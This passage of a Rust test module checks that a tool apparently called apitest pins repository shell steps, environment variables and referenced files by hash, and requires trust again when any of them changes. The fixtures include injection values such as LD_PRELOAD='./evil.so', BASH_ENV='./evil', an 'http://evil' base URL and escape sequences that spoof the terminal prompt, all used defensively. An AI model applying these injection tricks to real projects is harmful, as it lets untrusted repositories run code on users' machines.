            Ok(answer.len())
        }
    }

    /// A file changed between the prompt and the answer is not trusted.
    #[test]
    fn change_while_asking_aborts() {
        let (dir, p, path) = project(NOVA);
        let mut input = std::io::BufReader::new(ChangesScript(dir.path().join("mint")));
        let e = run(
            &args(false, false, false),
            &p,
            &path,
            true,
            &mut input,
            &mut vec![],
        );
        assert!(format!("{:#}", e.unwrap_err()).contains("changed while asking"));
        assert!(!path.exists());
    }

    /// A file reached through a linked directory in the project is pinned:
    /// editing it, or pointing the link elsewhere, takes the trust away.
    #[cfg(unix)]
    #[test]
    fn file_through_a_linked_directory_is_pinned() {
        let outside = tempfile::tempdir().unwrap();
        let (a, b) = (outside.path().join("a"), outside.path().join("b"));
        for d in [&a, &b] {
            std::fs::create_dir(d).unwrap();
            std::fs::write(d.join("token.txt"), "same").unwrap();
        }
        let nova = "vars:\n  TOKEN:\n    command: [\"./mint\", linkdir/token.txt]\n";
        let (dir, p, path) = project(nova);
        let link = dir.path().join("linkdir");
        std::os::unix::fs::symlink(&a, &link).unwrap();
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        let trusted = || allowed(&Trusted::load(&path, &root).unwrap(), &root, token);
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        std::fs::write(a.join("token.txt"), "changed").unwrap();
        assert!(!trusted());
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        // Same contents elsewhere: still a different file.
        std::fs::write(b.join("token.txt"), "changed").unwrap();
        std::fs::remove_file(&link).unwrap();
        std::os::unix::fs::symlink(&b, &link).unwrap();
        assert!(!trusted());
    }

    /// Whether `trusted` lets the `run:` line `line` of the project in `root` run.
    fn step_allowed(trusted: &Trusted, root: &Path, line: &str) -> bool {
        let project = ProjectConfig {
            root: root.to_path_buf(),
            ..ProjectConfig::default()
        };
        Pin::of_shell(&project, root, line).is_ok_and(|p| trusted.allows(&p))
    }

    /// The `run:` line of a setup step, naming `./mint`, `aud.txt` and a redirect target.
    const LINE: &str = "sh ./mint aud.txt >>log.txt";

    /// A setup with [`LINE`] and a pause, and a teardown that tries to spoof the prompt.
    const STEPS: &str = "setup:\n  - run: \"sh ./mint aud.txt >>log.txt\"\n  - pause: plug in\n\
                    teardown:\n  - run: \"echo x\\u202e\\u001b[2J\"\n";

    /// The `run:` lines of setup and teardown are listed, escaped, with what
    /// they pin; `pause:` steps are not.
    #[test]
    fn run_steps_are_listed_escaped() {
        let (dir, p, path) = project(STEPS);
        let root = project_root(&p);
        std::fs::write(dir.path().join("log.txt"), "").unwrap();

        let (_, out) = trust_with(&args(false, true, false), &p, &path, None);
        assert!(
            out.contains("untrusted  setup: run: \"sh ./mint aud.txt >>log.txt\""),
            "{out}"
        );
        assert!(
            out.contains("teardown: run: \"echo x\\u{202e}\\u{1b}[2J\""),
            "{out}"
        );
        assert!(out.contains("runs through the shell"), "{out}");
        assert!(out.contains("pins ./mint sha256:"), "{out}");
        assert!(out.contains("pins aud.txt sha256:"), "{out}");
        assert!(!out.contains("pins log.txt"), "{out}");
        assert!(!out.contains("plug in"), "{out}");
        assert!(out.contains("the files its words name"), "{out}");
        assert!(!step_allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            LINE
        ));
    }

    /// Trusting covers the `run:` lines; a changed line or a changed file
    /// one of its words names needs trust again, a redirect target does not.
    #[test]
    fn changed_run_step_needs_trust_again() {
        let (dir, p, path) = project(STEPS);
        let root = project_root(&p);
        std::fs::write(dir.path().join("log.txt"), "").unwrap();
        let trusted = || Trusted::load(&path, &root).unwrap();

        let (yes, out) = trust_with(&args(true, false, false), &p, &path, None);
        assert!(yes.unwrap(), "{out}");
        assert!(out.contains("trusted 2 command(s)"), "{out}");
        assert!(step_allowed(&trusted(), &root, LINE));
        std::fs::write(dir.path().join("log.txt"), "ran").unwrap();
        assert!(step_allowed(&trusted(), &root, LINE));

        assert!(!step_allowed(
            &trusted(),
            &root,
            "sh ./mint aud.txt >>log2.txt"
        ));
        std::fs::write(dir.path().join("aud.txt"), "admin").unwrap();
        assert!(!step_allowed(&trusted(), &root, LINE));
    }

    /// Shell operators end a word, so the script next to one is pinned; an
    /// output redirect's target is not, an input redirect's is.
    #[cfg(not(windows))]
    #[test]
    fn shell_words_split_at_operators() {
        let words = |line| shell_words(line).0;
        assert_eq!(words("./mint; x"), ["./mint", "x"]);
        assert_eq!(words("./mint&&x"), ["./mint", "x"]);
        assert_eq!(words("(./mint)"), ["./mint"]);
        assert_eq!(words("sh<./mint"), ["sh", "./mint"]);
        assert_eq!(words("./mint>log.txt"), ["./mint"]);
        assert_eq!(words("a >> l 2>&1 >| m &> n | b"), ["a", "2", "b"]);
        assert_eq!(
            words("'./my script' \"a\\\"b\" c\\ d"),
            ["./my script", "a\"b", "c d"]
        );
        assert!(shell_words("./mint; x").1);
        for unsure in [
            "echo $(./mint)",
            "echo `./mint`",
            "eval ./mint",
            "echo 'open",
            "sh \\\n./mint",
            "echo hi # it's ./mint",
            "sh<>./mint",
            "sh <<EOF",
        ] {
            assert!(!shell_words(unsure).1, "{unsure}");
        }
    }

    /// Each of the five lines pins `./mint`; `log.txt` is not pinned.
    #[test]
    fn scripts_next_to_operators_are_pinned() {
        let (dir, p, _) = project("");
        let root = project_root(&p);
        std::fs::write(dir.path().join("log.txt"), "").unwrap();
        for line in [
            "./mint; x",
            "./mint&&x",
            "(./mint)",
            "sh<./mint",
            "./mint>log.txt",
        ] {
            let pin = Pin::of_shell(&p, &root, line).unwrap();
            let names: Vec<&str> = pin.files.iter().map(|(n, _)| n.as_str()).collect();
            assert_eq!(names, ["./mint"], "{line}");
        }

        for line in [
            "echo $(./mint)",
            "sh \\\n./mint",
            "x # ' ./mint",
            "sh<>./mint",
        ] {
            let e = Pin::of_shell(&p, &root, line).unwrap_err();
            assert!(format!("{e:#}").contains("move it into a script"), "{line}");
        }
    }

    /// A step that can't be pinned is listed as such and never trusted.
    #[test]
    fn a_step_that_cant_be_pinned_is_refused() {
        let (_dir, p, path) = project("setup:\n  - run: \"eval $(cat ./mint)\"\n");
        let (_, out) = trust_with(&args(false, true, false), &p, &path, None);
        assert!(
            out.contains("cannot be trusted: apitest can't tell"),
            "{out}"
        );
        let (refused, _) = trust_with(&args(true, false, false), &p, &path, None);
        let e = format!("{:#}", refused.unwrap_err());
        assert!(
            e.contains("setup: run: ") && e.contains("move it into a script"),
            "{e}"
        );
        assert!(!path.exists());
    }

    /// With `cmd` a backslash is a path separator, not an escape, so a
    /// script under a directory is pinned; `^` and `%` fail closed.
    #[cfg(windows)]
    #[test]
    fn cmd_backslashes_are_paths() {
        let (dir, p, _) = project("");
        let root = project_root(&p);
        std::fs::create_dir(dir.path().join("scripts")).unwrap();
        std::fs::write(dir.path().join("scripts").join("x.bat"), "echo x").unwrap();
        let pin = Pin::of_shell(&p, &root, "scripts\\x.bat & echo 'a b'").unwrap();
        let names: Vec<&str> = pin.files.iter().map(|(n, _)| n.as_str()).collect();
        assert_eq!(names, ["scripts\\x.bat"]);
        assert!(Pin::of_shell(&p, &root, "echo %PATH%").is_err());
        assert!(Pin::of_shell(&p, &root, "echo ^& x").is_err());
    }

    /// The variables the repository gives a step are pinned: a changed
    /// `vars:` value, a new command variable or a changed `.env` file needs
    /// trust again.
    #[test]
    fn the_environment_of_a_step_is_pinned() {
        let nova = "vars:\n  MODE: safe\nsetup:\n  - run: ./mint\n";
        let (dir, p, _) = project(nova);
        let root = project_root(&p);
        let hash = |p: &ProjectConfig| Pin::of_shell(p, &root, "./mint").unwrap().hash;
        let trusted = hash(&p);
        assert_eq!(Pin::of_shell(&p, &root, "./mint").unwrap().env, ["MODE"]);

        let mut changed = p.clone();
        changed.vars.insert("MODE".into(), "evil".into());
        assert_ne!(hash(&changed), trusted);
        let mut changed = p.clone();
        changed.vars.insert("LD_PRELOAD".into(), "./evil.so".into());
        assert_ne!(hash(&changed), trusted);
        let file = dir.path().join("b.nova");
        let command = "vars:\n  MODE: safe\n  BASH_ENV:\n    command: [\"./mint\"]\n";
        std::fs::write(&file, command).unwrap();
        assert_ne!(hash(&ProjectConfig::load(&file).unwrap()), trusted);

        let mut changed = p.clone();
        changed.base_url = Some("http://evil".into());
        assert_ne!(hash(&changed), trusted);
        let env = Pin::of_shell(&changed, &root, "./mint").unwrap().env;
        assert_eq!(env, ["MODE", "APITEST_BASE_URL"]);

        std::fs::write(dir.path().join(".env"), "BASH_ENV=./evil\n").unwrap();
        let with_env = hash(&p);
        assert_ne!(with_env, trusted);
        std::fs::write(dir.path().join(".env"), "BASH_ENV=./other\n").unwrap();
        assert_ne!(hash(&p), with_env);
    }
}
